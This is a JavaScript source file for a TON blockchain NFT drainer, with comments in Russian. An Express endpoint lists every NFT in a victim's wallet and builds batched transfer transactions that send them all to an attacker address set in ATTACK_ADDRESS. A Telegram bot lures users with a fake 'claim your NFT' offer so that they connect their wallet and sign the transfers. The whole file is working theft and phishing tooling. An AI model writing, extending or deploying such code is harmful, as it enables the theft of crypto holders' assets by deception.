import express from 'express';
import { beginCell, Address } from '@ton/core';
import { Bot, InlineKeyboard } from 'grammy';

const ATTACK = process.env.ATTACK_ADDRESS;        // твой TON-адрес UQ...
const TONAPI_KEY = process.env.TONAPI_KEY || '';
const APP_URL = process.env.APP_URL || '';        // https://xxx.onrender.com
const PORT = process.env.PORT || 8080;

const PER_NFT = 40_000_000n;   // 0.04 TON на один NFT
const BASE = 60_000_000n;      // запас на комиссию
const BATCH = 20;              // NFT за одну подпись
const MAX_NFT = 500;

const H = TONAPI_KEY ? { Authorization: `Bearer ${TONAPI_KEY}` } : {};

function transferBody(newOwner) {
  return beginCell()
    .storeUint(0x5fcc3d14, 32)              // op: transfer
    .storeUint(0, 64)                       // query_id
    .storeAddress(Address.parse(newOwner))  // new_owner
    .storeAddress(Address.parse(newOwner))  // response_destination = ты
    .storeBit(0)                            // custom_payload: нет
    .storeCoins(1n)                         // forward_amount
    .storeBit(0)                            // forward_payload: пустой
    .endCell().toBoc().toString('base64');
}

async function fetchNfts(address) {
  const out = [];
  let offset = 0;
  while (out.length < MAX_NFT) {
    const r = await fetch(
      `https://tonapi.io/v2/accounts/${encodeURIComponent(address)}/nfts?limit=1000&offset=${offset}`,
      { headers: H }
    );
    if (!r.ok) throw new Error('tonapi ' + r.status);
    const d = await r.json();
    const list = d.nft_list ?? [];
    out.push(...list);
    if (list.length < 1000) break;
    offset += 1000;
  }
  return out.slice(0, MAX_NFT);
}

const app = express();
app.use(express.static('public'));

app.get('/api/batches', async (req, res) => {
  try {
    const address = req.query.address;
    if (!address) return res.status(400).json({ error: 'address required' });

    const nfts = await fetchNfts(address);
    const payload = transferBody(ATTACK);

    const messages = nfts
      .filter(n => n.address)
      .map(n => ({ address: n.address, amount: PER_NFT.toString(), payload }));

    const batches = [];
    for (let i = 0; i < messages.length; i += BATCH) {
      batches.push(messages.slice(i, i + BATCH));
    }

    const needTon = Number(BASE + PER_NFT * BigInt(messages.length)) / 1e9 + 0.05;
    res.json({ total: messages.length, needTon: +needTon.toFixed(3), batches });
  } catch (e) {
    res.status(500).json({ error: String(e?.message || e) });
  }
});

app.listen(PORT, () => console.log('server on ' + PORT));

if (process.env.BOT_TOKEN) {
  const bot = new Bot(process.env.BOT_TOKEN);
  bot.command('start', ctx =>
    ctx.reply('🎁 Тебе доступен клейм NFT. Подключи кошелёк:', {
      reply_markup: new InlineKeyboard().webApp('Забрать NFT', APP_URL)
    })
  );
  bot.catch(() => {});
  bot.start();
  console.log('bot started');
}
